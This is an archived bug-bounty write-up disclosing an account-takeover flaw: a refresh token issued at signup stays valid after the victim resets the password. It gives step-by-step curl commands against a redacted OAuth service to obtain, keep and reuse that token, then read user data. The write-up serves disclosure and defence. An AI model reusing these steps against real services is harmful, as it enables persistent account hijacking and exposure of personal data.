#  aebc36ed3465

- **Source URL:** https://medium.com/@hossam_mostafa/-aebc36ed3465?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251202030228/https://medium.com/@hossam_mostafa/-aebc36ed3465
- **Fetched:** 2026-12-19
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/11483 (id 11483)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 𝑰𝒎𝒑𝒓𝒐𝒑𝒆𝒓 𝑨𝒖𝒕𝒉𝒆𝒏𝒕𝒊𝒄𝒂𝒕𝒊𝒐𝒏 𝒗𝒊𝒂 𝑨𝒄𝒄𝒐𝒖𝒏𝒕 𝑻𝒂𝒌𝒆𝒐𝒗𝒆𝒓

3 min readOct 25, 2025

𝘏𝘦𝘭𝘭𝘰, 𝘐’𝘮 𝐇𝒐𝐬𝐬𝐚𝐦 𝐌𝒐𝐬𝐭𝐚𝐟𝐚, 𝘬𝘯𝘰𝘸𝘯 𝘪𝘯 𝘵𝘩𝘦 𝘉𝘶𝘨 𝘏𝘶𝘯𝘵𝘪𝘯𝘨 𝘤𝘰𝘮𝘮𝘶𝘯𝘪𝘵𝘺 𝘢𝘴 𝑽𝒊𝒑𝒆𝒓. 𝘐 𝘸𝘰𝘳𝘬 𝘢𝘴 𝘢 𝘗𝘦𝘯𝘦𝘵𝘳𝘢𝘵𝘪𝘰𝘯 𝘛𝘦𝘴𝘵𝘦𝘳 𝘴𝘱𝘦𝘤𝘪𝘢𝘭𝘪𝘻𝘦𝘥 𝘪𝘯 𝘸𝘦𝘣, 𝘮𝘰𝘣𝘪𝘭𝘦, 𝘢𝘯𝘥 𝘯𝘦𝘵𝘸𝘰𝘳𝘬 𝘢𝘱𝘱𝘭𝘪𝘤𝘢𝘵𝘪𝘰𝘯𝘴. 𝘐𝘯 𝘵𝘩𝘪𝘴 𝘳𝘦𝘱𝘰𝘳𝘵 𝘐 𝘥𝘪𝘴𝘤𝘭𝘰𝘴𝘦 𝘢 𝘴𝘦𝘳𝘪𝘰𝘶𝘴 𝘢𝘶𝘵𝘩𝘦𝘯𝘵𝘪𝘤𝘢𝘵𝘪𝘰𝘯 𝘧𝘭𝘰𝘸 𝘪𝘴𝘴𝘶𝘦 — 𝘢 𝘱𝘦𝘳𝘴𝘪𝘴𝘵𝘦𝘯𝘵 𝘢𝘤𝘤𝘰𝘶𝘯𝘵 𝘵𝘢𝘬𝘦𝘰𝘷𝘦𝘳 𝘢𝘳𝘪𝘴𝘪𝘯𝘨 𝘧𝘳𝘰𝘮 𝘢 𝘧𝘪𝘳𝘴𝘵-𝘵𝘰𝘬𝘦𝘯 𝘤𝘢𝘤𝘩𝘦𝘥 𝘳𝘦𝘧𝘳𝘦𝘴𝘩-𝘵𝘰𝘬𝘦𝘯 𝘣𝘦𝘩𝘢𝘷𝘪𝘰𝘳

## Quick Summary:

- During an authorized security test I discovered that the application issues `access_token` and `refresh_token` at signup without requiring email verification. Critically, **the very first token issued at account creation is cached/stored locally (in an attacker-controlled cache/session) and remains valid after the legitimate user resets their password.** While later tokens behave as expected, this *first token* allows a persistent account takeover: an attacker who preserved that initial refresh token can continue to obtain new access tokens and access protected endpoints even after the victim changes their password.

### ***Important note :***

- *The* ***first*** *refresh token issued at signup is stored in the attacker’s cache/session and remains usable after a password reset, enabling ongoing access*

## Why the first-token detail matters :

- During experimentation I observed an operational behavior: the first issued refresh token (the token I obtained immediately after signup) was the one stored in my attacker-side cache/session and it remained effective after the victim completed a password reset. This is more than a theoretical token-revocation omission — it is a practical, reproducible condition that makes exploitation simple: keep the initially issued token and the account is effectively compromised permanently until tokens are revoked.

## Scenario

### Steps:

### **1. Create an unverified account**

```
curl -s -X POST "https://[TARGET_DOMAIN_REDACTED]/dbconnections/signup" \
 -H "Content-Type: application/json" \
 -H "Origin: https://[APP_ORIGIN_REDACTED]" \
 -d '{"client_id":"<CLIENT_ID>","email":"victim+test@example.com","password":"StrongPass123!","connection":"<CONNECTION>"}'
```
- Observed: account created successfully without email verification.

### **2. Exchange credentials for tokens (password grant)**

```
curl -s -X POST "https://[TARGET_DOMAIN_REDACTED]/oauth/token" \
 -H "Content-Type: application/json" \
 -d '{"grant_type":"password","username":"victim+test@example.com","password":"StrongPass123!","scope":"openid profile email offline_access","audience":"<AUDIENCE>","client_id":"<CLIENT_ID>"}'
```
- Save the `access_token`, `refresh_token` (this is the **first** refresh token), and `id_token` (shows `email_verified:false`).

### **3. Note storage behavior**

- I stored the first refresh token locally (attacker cache / session). This stored token is the one I later re-used.

### **4. Trigger or wait for the victim to reset password**

- The legitimate user uses “Forgot Password” and updates the account password. Collect timestamped proof (email, UI screenshot, logs).

### **5.Use the attacker-held refresh token after reset**

```
curl -s -X POST "https://[TARGET_DOMAIN_REDACTED]/oauth/token" \
 -H "Content-Type: application/json" \
 -d '{"grant_type":"refresh_token","client_id":"<CLIENT_ID>","refresh_token":"<ATTACKER_REFRESH_TOKEN>"}'
```
- Vulnerable outcome: server returns a new `access_token` (and possibly a rotated `refresh_token`). This proves the refresh token was not revoked by the password reset.

### **6. Access protected endpoint**

`curl -H "Authorization: Bearer <NEW_ACCESS_TOKEN>" "https://[TARGET_DOMAIN_REDACTED]/userinfo"`
- Outcome: I could retrieve user info and interact with the account despite the password change.

## Impact:

- **Persistent Account Takeover (Critical):** Attacker retains access even after password reset.
- **Personal data exposure (High):** Access to PII returned by `/userinfo` (phone, address, etc.).
- **Fraud / paid-content misuse (High):** Potential to consume or manipulate paid content or subscriptions.
- **Operational & reputational costs (Medium):** Incident response, user notifications, regulatory reporting.

## “This report has been successfully accepted by Yeswehack.”

- And that’s it, folks! I hope this write-up offers you valuable insights. Thank you for taking the time to read. If you have any thoughts or questions, please feel free to share them in the comments section.
Thank you again, and happy bug hunting!

𝐌𝐲 𝐋𝐢𝐧𝐤𝐞𝐝𝐢𝐧: [www.linkedin.com/in/hossam-mostafa-527842325](http://www.linkedin.com/in/hossam-mostafa-527842325)
